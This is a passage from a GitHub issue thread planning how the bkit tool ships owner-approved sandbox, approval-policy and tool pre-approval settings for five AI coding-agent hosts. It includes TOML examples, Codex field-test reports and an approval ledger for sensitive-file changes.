  - **DONE WHEN:** `pnpm build` updates `dist/`; `pnpm tsx .bkit/core/engine/cli.ts upgrade` refreshes the mirrors and re-pins `.bkit/version`; `bkit check` exits 0; a fresh scratch consumer run (`node dist/cli.js install --claude --codex --antigravity --cursor --opencode=openrouter --tracker=github` → `check` → `upgrade` → `uninstall --codex`) shows every expected file on disk and the tracker tip in `.bkit/advisories.md`
  - **DONE WHEN (real Codex, by hand):** in a Codex-trusted checkout carrying the new `.codex/config.toml`, `codex app-server --print-startup-config` exits 0 from the checkout and from the home directory; `codex sandbox` with the project default and with `-P bkit` allows a temporary write in `.git`, `~/.cache/bkit` and `~/.local/share/direnv/allow`, and denies writes in `.git/hooks`, `.codex` and `.agents`. Record the Codex version, or "not run" with the reason when the binary or a trusted checkout is missing
  - **TEST FIRST:** n/a — docs, ledgers, build output and dogfood verification
<!-- bkit:task 5 end -->
<!-- bkit:group 1 end -->

### Open Questions & Assumptions

- **Q1 — Drop the Cursor and OpenCode tracker pre-approvals? (decided by the owner, 2026-12-20: drop, owner's words: "ok"; for Cursor replaced on 2026-12-29: keep, owner's words: "yes to the 1282 changes"):** the owner approved writing `Mcp(github:*)`, `Mcp(linear:*)`, `Mcp(jira:*)` into `.cursor/cli.json` and `"github_*"`, `"linear_*"`, `"jira_*"` into `.opencode/opencode.json` ([approval comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840872782)). The field tests then ran the GitHub MCP with 0 prompts without them on Grok Build, then recorded as the Cursor CLI (`"allow": []`, both modes), Cursor IDE (which ignores `.cursor/cli.json` entirely) and OpenCode CLI and Desktop 2.6.5.
  - Decided for OpenCode: A) drop them, because they change nothing there (`Decision order` step 3).
  - Decided for Cursor: B) write the entry for the configured tracker. The separate Cursor CLI rejected a tool call without it and ran the call with it, when started without `--force` or `--auto-review` ([comment 8179546489](https://github.com/cbartens/bkit/issues/1282#issuecomment-8179546489)). The reason for dropping it was wrong for this program (`Decision order` step 3).
- **Settled defaults:**
  - Codex `approval_policy` is `"on-request"` (owner decision, [comment 7839610694](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694)); the field tests confirmed `never` stops worker dispatches.
  - Codex `approvals_reviewer` stays consumer-owned: bkit preserves it and never writes it. The manager chat and worker chats may each use `user` or `auto_review`. An owner answer needs no prompt, so the manager chat does not need `user`.
  - `model_auto_compact_token_limit` stays a consumer tip (`549-compaction-threshold-is-a-tip-not-shipped`) and is preserved.
  - Consumer `[mcp_servers.*]` tables stay consumer-owned; the tracker case is a tip, not a write.
  - bkit writes the four `codex_app` per-tool approvals (owner answer, [comment 7841405793](https://github.com/cbartens/bkit/issues/1282#issuecomment-7841405793)); the exact change is approved below.
  - bkit writes only bkit's own runtime folders into `[permissions.bkit.filesystem]`. Package-cache folders depend on the consumer's stack, so they stay consumer-owned; bkit keeps them per key.
  - `~/.config/bkit` (owner-managed `launchd.env`, `disk-prune.mjs`) stays read-only.
  - bkit never writes a host's user-level file or app state; it checks the readable ones with `bkit check` advisories, which [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279) reuses at manage start.
  - The real Codex checks run by hand at dogfood time, not in the test suite: CI has no Codex binary, and `docs/testing.md` forbids a test that skips when a tool is missing.
- **Assumption [check in Task 5]:** Codex 0.179.0 expands `~/` in `[permissions.bkit.filesystem]` keys and does not fail on a path that does not exist yet. Source: the field report ([comment 7858854360](https://github.com/cbartens/bkit/issues/1282#issuecomment-7858854360)) only. → If wrong, the real Codex check in Task 5 fails, and the grants need another form before release.
- **Q103 and Q134, answered A by the owner on 24 December 2026:** both answers ([Q103](https://github.com/cbartens/bkit/issues/1282#issuecomment-8029741129), [Q134](https://github.com/cbartens/bkit/issues/1282#issuecomment-8048891077)) are written into the docs and ledger steps above.

### Sensitive-file changes

The owner approved, on 18 December 2026 ([approval comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840872782)), exactly these items, which stand as written: the Codex root keys, `[permissions.bkit]` and `[permissions.bkit.filesystem.":workspace_roots"]` in the project `.codex/config.toml`; `codex-config.ts` merging and stripping them; writing the file from `codex.ts` and `upgrade.ts`; registering it in `manifest.ts` and stripping it in `uninstall.ts`; and `bkit check` drift on a managed `approval_policy = "never"`. The owner approved every item below on the date it names.

- **APPROVED by the owner on 2026-12-20 ("ok"):** project `.codex/config.toml` as written by `.bkit/core/engine/install/codex-config.ts`: `[permissions.bkit.filesystem]` with `"~/.cache/bkit" = "write"` and `"~/.local/share/direnv/allow" = "write"`, merged per key so consumer keys and stricter values are kept (Task 1).
- **APPROVED by the owner on 2026-12-20 ("ok"):** project `.codex/config.toml` as written by `.bkit/core/engine/install/codex-config.ts`: the four `codex_app` per-tool approvals (`create_thread`, `send_message_to_thread`, `attach_worktree`, `set_thread_archived`, each `approval_mode = "approve"`) under `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]`. The owner chose this route on 18 December 2026; the exact change still needs approval (Task 1).
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/install/codex-config.ts`: keeps consumer `approvals_reviewer`, other `[plugins.*]` entries and consumer filesystem keys verbatim, never writes `[mcp_servers.*]`, and writes no absolute path or `workspace_roots` grant (Task 1).
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/checks/after/host-permissions.ts` and its caller `.bkit/core/engine/checks/after/index.ts` (`bkit check` code), Task 2: `cwd` passed to `detectUserHostSettings`; new dangling-selector advisory; shorter `sandbox-mode` / `sandbox-override` actions; removal of the `approval-policy` advisory.
- **APPROVED by the owner on 2026-12-24 ("Approve all three"):** `.bkit/core/engine/checks/after/host-permissions.ts`, Task 2: remove the `approvals-reviewer` advisory; Task 3: the Antigravity `Ask` grants. **Dropped on 2026-12-26:** the advisory lists no `Ask` grant, because #1358 removed the owner-answer prompt.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/checks/after/host-permissions.ts` (`bkit check` code), Task 3: Claude `"manual"` flagged with the new action; Antigravity `AGENT_PERMISSION_PRESET_DEFAULT` matched with the new action; new read-only Antigravity grants advisory.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/checks/tips/detect.ts` and `.bkit/core/engine/checks/tips/catalogue.ts` (`bkit check` / `bkit tips` code), Task 3: the `codex-mcp-approval` tip also reports the configured tracker's missing or unapproved table.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `dist/**` (compiled check and install code), Task 5: regenerated by `pnpm build`, with no hand edit.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/version` (hashes `bkit check` drift detection compares), Task 5: re-pinned by `pnpm tsx .bkit/core/engine/cli.ts upgrade` for the re-rendered `.bkit/providers.md`, with no hand edit.

Added on 2026-12-21:

- **APPROVED by the owner on 2026-12-24 ("Approve all three"):** `.bkit/core/engine/checks/after/host-permissions.ts` (`bkit check` code), Task 2: `codexValue` also reads single-quoted TOML literal strings (deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`).

Added on 2026-12-29:

- **APPROVED by the owner on 2026-12-29 ("yes to the 1282 changes"):** `.cursor/cli.json` as written by `writeCursorCliPermissionsArtifact` in `.bkit/core/engine/install/cloud-env.ts`: one `Mcp(<tracker>:*)` entry in `permissions.allow` for the configured tracker (Task 4). The `deny` rows do not change.

### Breaking Changes & Naming

Additive for consumers on `bkit install` / `bkit upgrade`: Codex installs now create or merge `.codex/config.toml`, including two home-folder write grants for bkit's own cache and direnv folders. Cursor installs with a tracker gain one pre-approval for that tracker in `.cursor/cli.json`. `bkit check` drops the home `approval-policy` and `approvals-reviewer` advisories and gains the selector advisory, the Claude `"manual"` and Antigravity `_DEFAULT` cases and the Antigravity grants advisory; all are advisories, never blockers. New finding ids follow the existing `host-user-{key}-{file slug}` shape: `host-user-permissions-selector-…` and `host-user-permission-grants-…`. A consumer on Codex with a tracker and no approved tracker table sees the `codex-mcp-approval` tip.

### Out of Scope

<!-- prettier-ignore -->
| Item | Where it belongs |
| --- | --- |
| Cursor `.cursor/hooks.json` uses the invalid event name `"sessionStop"`, so Cursor IDE 3.35.11 and CLI grok 2.0.25 reject the whole file and run none of its hooks | [#1289 — Cursor ignores all bkit hooks: hooks.json uses unknown sessionStop](https://github.com/cbartens/bkit/issues/1289) |
| Three guard-hook bugs from the field tests: `bkit-readguard.cjs` marks `.env` as read after `bkit-guardrails.cjs` refused it once, so the identical retry is blocked (Claude CLI, Antigravity); `bkit-gateguard.cjs` holds a host's own out-of-repo plan file (`~/.claude/plans/*.md`, Antigravity `plan.json`); a Codex `spawn_agent` subagent shares its parent's session ID in the refused-once retry cache | [#1290 — Guard hooks: refused reads, host plan files, Codex subagent retries](https://github.com/cbartens/bkit/issues/1290) |
| OpenCode subagent `tools:` frontmatter and `opencode api` self-approval | [#1287 — OpenCode subagents override rules and opencode api self-approves](https://github.com/cbartens/bkit/issues/1287) |
| OpenCode plugin path, working directory and compaction behaviour | [#1288 — OpenCode v2 plugins miss read path, repo cwd and compaction](https://github.com/cbartens/bkit/issues/1288) |
| Pre-release parity gate and Grok Build compatibility (`cursor_hook_entries`, `Shell` vs `Bash` matcher, `.cursor/agents/` loading), and reading the Cursor CLI's `~/.grok/config.toml` (deferral `1143-cursor-grok-config-permission-mode-check`) | [#1283 — Feature: Close host parity gaps and gate them pre-release](https://github.com/cbartens/bkit/issues/1283) |
| Showing these checks as tips at manage start | [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279), v7 |
| Manager docs and prompt: tracker-action authorization in the Codex opening block, live thread settings, linked checkouts under `~/.codex/worktrees/` that cannot write `<git-common>/bkit-outbox`, OpenCode native session tools | [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260) |
| Editing any user-level home file or app setting | Never written by bkit; checked by the advisories above |
| Package-cache filesystem grants (`~/.npm`, pnpm store, `~/.cache/uv`) | Consumer-owned, because they depend on the stack; the merger keeps them |
| Moving `.pnpm-store/` (`.bkit/shared/gitignore:3`) inside the managed `bkit:start` / `bkit:end` block | Suggested new issue, if the owner wants it |

### Smallest fix

Add `codex-config.ts` (TOML merge and strip) wired into Codex install, upgrade and uninstall; correct the read-only advisories in `host-permissions.ts` and the `codex-mcp-approval` tip to the measured winners; pre-approve the configured tracker for the Cursor CLI; lock all five hosts with one parity test; and rewrite the `providers.md` rows the field tests proved wrong. It leaves out every home-file write and every host setting that lives in app state, and gives up automatic checks for the ones no file holds (Claude Bypass permissions, Cursor Run Mode, Antigravity per-chat presets).

### How it was found

A code audit of all five host install modules on `dev` (18 December 2026), then the field tests run under [the protocol](https://github.com/cbartens/bkit/issues/1282#issuecomment-7841703560) on every host, surface and role (19-20 December 2026).

### References

- [#1257 — Feature: Unblock bkit worktrees in Codex CLI and Desktop](https://github.com/cbartens/bkit/issues/1257)
- [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279)
- [#1280 — Document what makes bkit-manage runs smooth across every host](https://github.com/cbartens/bkit/issues/1280)
- [#1358 — Record owner answers from the manager chat with no Allow prompt](https://github.com/cbartens/bkit/issues/1358)
- [#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234) (added the prompt that #1358 removed)
- [#1283 — Feature: Close host parity gaps and gate them pre-release](https://github.com/cbartens/bkit/issues/1283)
- [#1143 — Guard: refuse once instead of asking; manager reviews retries](https://github.com/cbartens/bkit/issues/1143)
- [#752 — Area: Agent hosts and model providers](https://github.com/cbartens/bkit/issues/752)
- `.bkit/core/.bkit/providers.md` § Codex sandbox profile for worktrees, § Permissions / auto-approve, § MCP servers — one source, five hosts, § Smooth managed runs, § Long-running shell commands
- `.bkit/core/engine/install/modules/codex.ts`, `.bkit/core/engine/install/manifest.ts`, `.bkit/core/engine/commands/install/upgrade.ts`, `.bkit/core/engine/commands/install/uninstall.ts`
- `.bkit/core/engine/checks/after/host-permissions.ts` (`alignmentFindings`, `detectUserHostSettings`), `.bkit/core/engine/checks/tips/detect.ts`, `.bkit/core/engine/checks/tips/catalogue.ts`, `.bkit/core/engine/install/hosts.ts`
- `docs/decisions.jsonl` keys `modules-dispatch-render-and-reconcile-mechanics`, `549-compaction-threshold-is-a-tip-not-shipped`, `1280-claude-desktop-managed-runs-use-bypass-permissions`, `1280-managed-run-host-access-advice-kept`, `1143-codex-live-check-untrusted-layer`
- Field tests on this issue: Codex [CLI](https://github.com/cbartens/bkit/issues/1282#issuecomment-7857600759), [Desktop](https://github.com/cbartens/bkit/issues/1282#issuecomment-7857928193), [package caches](https://github.com/cbartens/bkit/issues/1282#issuecomment-7858339459), [tracker review](https://github.com/cbartens/bkit/issues/1282#issuecomment-7858637405), [runtime folders](https://github.com/cbartens/bkit/issues/1282#issuecomment-7858854360); Claude [CLI](https://github.com/cbartens/bkit/issues/1282#issuecomment-7864859670), [Desktop](https://github.com/cbartens/bkit/issues/1282#issuecomment-7865149078); Antigravity [CLI](https://github.com/cbartens/bkit/issues/1282#issuecomment-7876838093), [App](https://github.com/cbartens/bkit/issues/1282#issuecomment-7877637851), [owner ship-list](https://github.com/cbartens/bkit/issues/1282#issuecomment-7877809595); OpenCode [CLI](https://github.com/cbartens/bkit/issues/1282#issuecomment-7878688183), [Desktop](https://github.com/cbartens/bkit/issues/1282#issuecomment-7878897406); Cursor [CLI](https://github.com/cbartens/bkit/issues/1282#issuecomment-7879524096), [IDE](https://github.com/cbartens/bkit/issues/1282#issuecomment-7879876183)

## Issue comment — posted 2026-12-18T05:45:56.000Z

Expanded scope per owner direction (18 December 2026) to cover **all five supported hosts** (Claude, Codex, Antigravity, Cursor, and OpenCode):
- **Title updated:** `Ship aligned smooth-run host settings across all five hosts`.
- **Task 1** unchanged (ship and non-destructively merge project `.codex/config.toml`).
- **Added Task 2:** audit and align shipped smooth-run settings across Claude, OpenCode, Cursor, and Antigravity, locked together by a five-host smooth-run alignment parity test in `index.integration.test.ts` (clearly separating repo-shipped settings from user/UI settings handled at startup by [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279)).
- **Renumbered:** old Task 2 → Task 3.

## Issue comment — posted 2026-12-18T06:04:51.000Z

Updated to build-ready (`next:build`, 18 December 2026) after auditing all five host install modules on `dev`:
- **Three concrete code gaps verified and scoped into 4 tasks (1 group):**
  1. **Codex:** ship and non-destructively merge project `.codex/config.toml` (`codex-config.ts` wired into `codex.ts`, `manifest.ts`, `upgrade.ts`, `uninstall.ts`), placing root keys (`default_permissions = "bkit"`, `approval_policy = "never"`) above the first `[table]` header and keeping consumer root keys and `[mcp_servers.*]` tables intact.
  2. **Cursor:** pre-approve tracker MCPs (`Mcp(github:*)`, `Mcp(linear:*)`, `Mcp(jira:*)`) in `writeCursorCliPermissionsArtifact` (`cloud-env.ts:629`), matching Claude.
  3. **OpenCode:** pre-approve tracker MCPs (`"github_*"`, `"linear_*"`, `"jira_*"`) in `.bkit/shared/.opencode/opencode.json`, matching Claude.
- **Claude** and **Antigravity** repo-level configs already align; their user/UI controls (`Bypass permissions`, `Turbo`, app toggles, UI MCP grants) stay checked at startup by [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279).
- Swapped label `next:plan` → `next:build`.

## Issue comment — posted 2026-12-18T11:51:52.000Z

## Codex Desktop field report and regression checks for the installer

A trusted consumer repo on macOS with Codex CLI 0.166.0 exposed three separate problems during a managed run. The project profile fixed Git writes. A later home-level profile selection broke Custom mode. The manager prompt also blocked the worktree path required by the host.

### Reproduction and verified configuration

1. With `sandbox_mode = "workspace-write"` in `~/.codex/config.toml`, the legacy setting took precedence over the project profile. `bkit check` warned that Git could not create worktrees. Remove legacy `sandbox_mode` and any `[sandbox_workspace_write]` from loaded configs when migrating to named profiles.
2. The project profile below passed the sandbox checks. Later, the home file also contained `default_permissions = "bkit"` with no home `[permissions]` table. Switching an existing Desktop chat to **Custom (config.toml)** produced `invalid thread settings override` with `default_permissions requires a [permissions] table`. The same app-server startup check **passed in the repo and failed from home**. A successful repo check alone misses this failure. We did not establish what wrote the home selector.
3. We fixed the home configuration locally by giving the named profile a workspace-only definition and keeping the built-in workspace profile as the default. The trusted project adds the extra permissions. This is a tested recovery for the dangling selector, not a requirement to change every user's home file.

**Project file managed by install and upgrade** — `.codex/config.toml`

```toml
default_permissions = "bkit"
approval_policy = "never"

[permissions.bkit]
extends = ":workspace"
network.enabled = true

[permissions.bkit.filesystem.":workspace_roots"]
".git" = "write"
".git/hooks" = "read"
```

Keep root keys above the first table. Preserve unrelated settings and tables verbatim. The consumer's `model_auto_compact_token_limit = 300000` and `[mcp_servers.serena]` survived. Leave `approvals_reviewer` and MCP approvals consumer-owned.

**Owner-managed recovery example** — `~/.codex/config.toml`

```toml
default_permissions = ":workspace"

[permissions.bkit]
extends = ":workspace"
```

Merge into existing settings, replacing the conflicting selector and avoiding duplicate tables. Keep network and Git exceptions out of the home profile. **Install, upgrade, check and uninstall must leave home files untouched.** Surface a targeted advisory when a home selector cannot resolve independently. Coordinate the startup tip with [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279). A valid project-only setup without a home selector should stay valid.

### Evidence and additions to the test matrix

<!-- prettier-ignore -->
| Check | Observed result |
| --- | --- |
| Run `codex app-server --print-startup-config` separately from home and the trusted repo, checking exit status | Before recovery, home failed and the repo passed. Both passed afterwards. |
| Read the effective config from both locations | Home selected `:workspace`. The repo selected `bkit` with network enabled and the Git exceptions. |
| Run `codex sandbox` with the project default and with `-P bkit` | Both allowed a temporary write in `.git` and denied writes in `.git/hooks`, `.codex` and `.agents`. |
| Start an ephemeral app-server thread with `:workspace`, then call `thread/settings/update` with `permissions = "bkit"` | The existing thread accepted the change without running a model turn. |
| Run `bkit check` after the project fix | Zero pending writes and no legacy sandbox advisory. This alone did not verify the Desktop switch. |

Add isolated home/project fixtures for the legacy override, missing home table, undefined profile name, valid project-only setup and layered recovery. Assert the advisory names the failing layer, home bytes stay unchanged through the installer lifecycle, and uninstall preserves unrelated project entries. Keep the real Codex checks as smoke tests where the binary is available.

### Manager prompt and worktree handling

[#1257 — Feature: Unblock bkit worktrees in Codex CLI and Desktop](https://github.com/cbartens/bkit/issues/1257#issuecomment-7775969651) added discovery and adoption. The installed engine still defaults to `.worktrees/{FID}` when creating a new checkout from the main repo. Changing permissions cannot override a host's path requirement.

- Keep the manager on `dev`. Reuse a registered checkout after verifying the repository and feature branch. Prefer `.worktrees/{FID}` when permitted. Where the host requires `~/.codex/worktrees/<name>/<repo>` and the owner allows it, start the worker inside that linked checkout so setup can adopt it. For design, plan or build, detached adoption requires a clean checkout, no active rebase and no other holder of the target branch.
- Record the returned `worktreePath`, branch and ownership for retries, monitoring, recovery and landing. Verify access to the shared Git directory and `<git-common>/bkit-outbox` from the worker. A linked checkout's `.git` pointer alone does not grant access to the main repo's Git directory.
- Verify the manager and first worker's effective permission modes before starting a wave. Check the actual thread settings after selecting Custom. Respect owner restrictions, hold only blocked starts, and leave host-owned cleanup to the host. Never force removal.

The [detailed manager prompt changes on #260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260#issuecomment-7838378963) cover both conflicting instructions and cleanup. Keep the installer guidance consistent with those changes. The Desktop picker retry and a full host-managed worker run remain unverified.

## Issue comment — posted 2026-12-18T11:54:51.000Z

## Owner decision — use `on-request` for Codex

This supersedes the `never` recommendation in the [earlier field report](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839545026). The required project root settings are

```toml
default_permissions = "bkit"
approval_policy = "on-request"
```

With Git access working, Codex refused two worker dispatches with “MCP tool call requires approval, but approval policy is never”. Neither message arrived. The parent status update had also been refused. A working sandbox alone cannot establish that manager tools can request approval.

I updated the issue's success criteria, merge example, Task 1, regression coverage and settled defaults. Install and upgrade must write `on-request`, and `bkit check` must flag a managed `never` value as drift. Preserve the bkit sandbox, Git hook protection, consumer reviewer choice and MCP tables. Keep home files untouched. No tasks were removed or renumbered.

**Verified locally on Codex CLI 0.166.0.** With only the project approval policy changed, fresh app-server threads using the project default and explicit `bkit` both reported `on-request` and the configured user reviewer. The sandbox still allowed writes to `.git` and protected `.git/hooks`, `.codex` and `.agents`. No directory access was added. Live dispatch and parent update retries were not part of this verification.

Please review the revised acceptance criteria alongside [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260).

## Issue comment — posted 2026-12-18T12:22:55.000Z

## Codex Desktop follow-up — verify existing chats and linked checkout access

This extends the [on-request decision](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694) and the [manager preflight on #260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260#issuecomment-7839615395). Keep `approval_policy = "on-request"` and the `bkit` sandbox. We found two gaps that a successful project config check missed.

### 1. Existing Desktop chats retained their old approval policy

On macOS, the Desktop app bundled Codex 0.178.0-alpha.5, while the standalone CLI was 0.166.0. Both home and trusted project configs resolved to `on-request`, with no legacy sandbox override. A fresh app-server thread worked. After a restart, all five existing chats displayed `bkit`, but **new diagnostic turns in the manager and four workers still recorded `never`**. Two worker dispatches had previously been refused before delivery.

The following recovery worked for this run. Treat it as a troubleshooting tip, not a universal requirement.

1. In the affected chat select **Ask for approval**. Send a direct diagnostic message that asks for the current approval policy, Git and network access, with no work resumed.
2. Verify `on-request`. This intermediate mode selected `:workspace`, made Git metadata read-only and restricted network access.
3. Select **bkit** again and send the same diagnostic directly. Verify the effective policy, reviewer, profile, Git access and network together. All five chats eventually recorded `on-request` with the `bkit` profile, network enabled, writable main `.git` and read-only `.git/hooks`.

We did not isolate whether the picker transition or direct turn was decisive. Do not rely solely on the picker label, config file, fresh CLI session or equality between manager and worker settings. Check the actual manager and each worker before dispatch. Report unknowns explicitly. Keep retries separate from diagnosis and subject to the owner's approval.

### 2. A valid bkit profile can still exclude a worker's checkout

A planning worker started in the main repo. Its registered feature checkout was a separate workspace under `~/.codex/worktrees/<fid>/<repo>`. The worker could write the main Git metadata but could not write its assigned checkout. Git registration and a writable outbox do not grant workspace access. The linked checkout also predated the policy fix and still contained `approval_policy = "never"`. Its config was not the active layer in the main-repo chat. Check for drift again if changing the worker's working directory.

**What worked locally.** A separate profile extending `bkit` with the checkout as an additional root passed the CLI write probe, but the running Desktop picker only offered `bkit`. We removed the temporary profile. With the owner's approval we added the exact checkout to the existing `bkit` profile in the home file and restored the built-in home default. The trusted project still selects `bkit` and supplies the Git and network rules.

Owner-managed home example (merge into existing settings and replace the placeholder with the absolute registered path):

```toml
approval_policy = "on-request"
default_permissions = ":workspace"

[permissions.bkit]
extends = ":workspace"

[permissions.bkit.workspace_roots]
"/absolute/path/to/.codex/worktrees/<fid>/<repo>" = true
```

**Scope:** All chats selecting `bkit` gain access to that exact checkout. The built-in home default keeps unrelated workspaces out. Remove the grant when the checkout is retired. Prefer session-specific roots when the host supports them. See [Codex workspace roots and profile inheritance](https://learn.chatgpt.com/docs/permissions).

From the main repo, the Desktop binary's sandbox denied a temporary write in the linked checkout before this change. Both the project default and explicit `-P bkit` passed afterwards. The main `.git` was writable. Main `.git/hooks`, checkout `.codex` and `.agents`, and the checkout's parent stayed protected. An unrelated workspace using its default profile was denied. These were real create-and-remove probes. The existing worker was left idle, so its next turn still needs to confirm the new root. No dispatches were retried.

### Upstream changes and regression coverage

- Keep install and upgrade project-scoped. Never write user home settings, commit machine-specific paths, broaden the default profile to every worktree, grant blanket direnv trust, or recommend Full access to solve a missing root.
- In manager start checks and worker setup, resolve the actual Git worktree and common Git directory. Check branch, repository identity, ownership and the worker's effective access to its checkout, Git metadata and shared outbox. Check hook protections. Prefer supplying the exact checkout as a worker-specific runtime workspace root where supported. Otherwise show a scoped owner action and recheck from that worker. Support a derived profile with the required effective permissions.
- Test an existing chat with stale `never`, a worker on plain `:workspace`, a valid worker in a repo-local checkout, a hosted checkout outside the roots, and a linked checkout with a stale config. Verify that only the blocked worker pauses. Check the parent directory and unrelated checkouts remain protected. Document removal of temporary profile entries after host-owned cleanup.
- Keep separate evidence for config resolution, the live thread policy, the sandbox write probe and successful message delivery. A passing probe alone does not prove that a dispatch or workflow ran.

## Issue comment — posted 2026-12-18T12:42:37.000Z

## Codex Desktop worker management — scope tool approvals separately from the sandbox

A live manager using `bkit` + `on-request` + `approvals_reviewer = "user"` still prompted for `codex_app.create_thread`. Earlier, `never` had blocked worker messages outright. The manager used the bundled plugin `codex-app-tools@openai-bundled`. An approval for a standalone server such as Serena does not cover this plugin.

### Tested project configuration

For projects that explicitly opt into worker management, add these overrides to the trusted project's `.codex/config.toml` alongside the existing `bkit` profile and `approval_policy = "on-request"`.

```toml
[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]
create_thread.approval_mode = "approve"
send_message_to_thread.approval_mode = "approve"
attach_worktree.approval_mode = "approve"
set_thread_archived.approval_mode = "approve"
```

The four tools cover worker creation, dispatch, linking an existing checkout and archiving or restoring a chat. The scope is per tool in the trusted project. It does **not** restrict the destination to this run's worker IDs. Keep explicit owner authorization and target checks in the manager prompt. Leave deletion, sharing, other servers, publishing and all unrelated tools under their existing policies. No server-wide pre-approval.

### Keep three decisions separate

- The sandbox controls filesystem and network access. Full access removes those boundaries, including the sandbox's protection for Git hooks. It does not configure the plugin's per-tool approval modes.
- `on-request` allows required prompts. A user reviewer receives them directly. **Approve for me** uses `approvals_reviewer = "auto_review"` for eligible requests, including eligible MCP calls. Automatic review can decline. Keep the reviewer consumer-owned. The Desktop app server accepted `bkit` + `on-request` + `auto_review` in an ephemeral test without changing the live settings.
- Per-tool `approve` is an explicit exception to the usual review path. It does not supply task authorization or override managed restrictions. See [OpenAI's configuration reference](https://learn.chatgpt.com/docs/config-file/config-reference) and [Auto-review](https://learn.chatgpt.com/docs/sandboxing/auto-review).

### Installer and regression checks

1. Document this as a targeted opt-in. Merge idempotently without adding a duplicate standalone `[mcp_servers.codex_app]` or forcing plugin activation. Preserve explicit consumer restrictions, existing plugin tables, unrelated tools, home settings and reviewer choice. On uninstall remove only bkit-owned entries.
2. Test fresh and existing plugin tables, a stricter consumer override, an absent or disabled plugin, trusted project versus home, and repeated upgrade. Check the effective plugin/server/tool IDs, not just TOML syntax.
3. Both Desktop 0.178.0-alpha.5 and CLI 0.166.0 loaded exactly the four overrides via strict app-server `config/read` in the project, with no server default and no overrides in the home context. The home file was unchanged. Verify prompts and delivery on the next authorized live run. No worker was created, messaged or archived for this test.

Related manager changes belong in [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260).

## Issue comment — posted 2026-12-18T12:48:21.000Z

## Codex Desktop — verified automatic review with the bkit sandbox

The owner selected **Approve for me** behavior for the managed project. Set these root keys above the first table in the trusted project's `.codex/config.toml` and retain the existing `[permissions.bkit]` definition.

```toml
default_permissions = "bkit"
approval_policy = "on-request"
approvals_reviewer = "auto_review"
```

Keep automatic review an explicit project choice. Document this combination, preserve consumer reviewer choices on upgrade and leave home settings alone. The project setting overrode a home reviewer of `user` in this test. Keep the [four targeted worker tool approvals](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840685205) separate. They remained intact.

`on-request` lets eligible requests reach the reviewer. `auto_review` sends them to automatic review, which can still decline. `never` prevents interactive review. Full access removes the sandbox boundary and is unnecessary for this combination. See [OpenAI’s Auto-review guide](https://learn.chatgpt.com/docs/sandboxing/auto-review).

### Verification and regression cases

- Verified with Desktop’s bundled Codex 0.178.0-alpha.5 and standalone CLI 0.166.0. Both strict app-server config reads and fresh ephemeral project threads, with **no thread overrides**, resolved `bkit`, `on-request`, `auto_review`, workspace writes and network access. Home still resolved `:workspace`, `on-request`, `user`.
- Existing sessions differed. At the first check following the edit, the active manager and two active workers were still on turns started before the change. All three used `on-request` with reviewer `user`. New diagnostic turns in the two idle worker chats retained `on-request/user` and `never/user` respectively. All five showed `bkit`.
- Include cases for fresh threads, existing turns, resumed chats and replacement workers. Compare the **effective** policy, reviewer, profile and workspace access independently. A correct file or profile badge cannot establish the live reviewer. Report stale session settings separately from file drift. Do not interrupt active work or silently change an owner's reviewer.

Related manager checks belong in [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260).

## Issue comment — posted 2026-12-18T12:50:41.000Z

## Owner approval of the sensitive-file changes

The owner approved the sensitive-file changes in this plan as the issue body stands now. He answered "Yes, on-request (Recommended)" on a question card in the manager chat of [#1094 — Manage: v6.4 milestone](https://github.com/cbartens/bkit/issues/1094) on 18 December 2026. This matches his own [decision to use `on-request` for Codex](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694).

**Correction:** the manager's first wording of the question wrongly said `approval_policy = "never"`. The owner approved `on-request`, not `never`.

### What the approval covers

These are the host settings bkit installs into consumer repos so that managed runs go smoothly.

- **Codex, new project file `.codex/config.toml`:** root keys `default_permissions = "bkit"` and `approval_policy = "on-request"` above the first table, plus `[permissions.bkit]` (`extends = ":workspace"`, `network.enabled = true`) and `[permissions.bkit.filesystem.":workspace_roots"]` (`".git" = "write"`, `".git/hooks" = "read"`). Consumer root keys and `[mcp_servers.*]` tables survive install, upgrade and uninstall.
  - `.bkit/core/engine/install/codex-config.ts` (new): merges and strips those entries (Task 1).
  - `.bkit/core/engine/install/modules/codex.ts` and `.bkit/core/engine/commands/install/upgrade.ts`: write the file on install and upgrade (Task 2).
  - `.bkit/core/engine/install/manifest.ts` (`CODEX_MANIFEST`) and `.bkit/core/engine/commands/install/uninstall.ts`: register the file, and on uninstall remove only bkit's entries (Task 2).
  - `bkit check` reports drift when a managed entry is missing or changed, including a managed `approval_policy = "never"`.
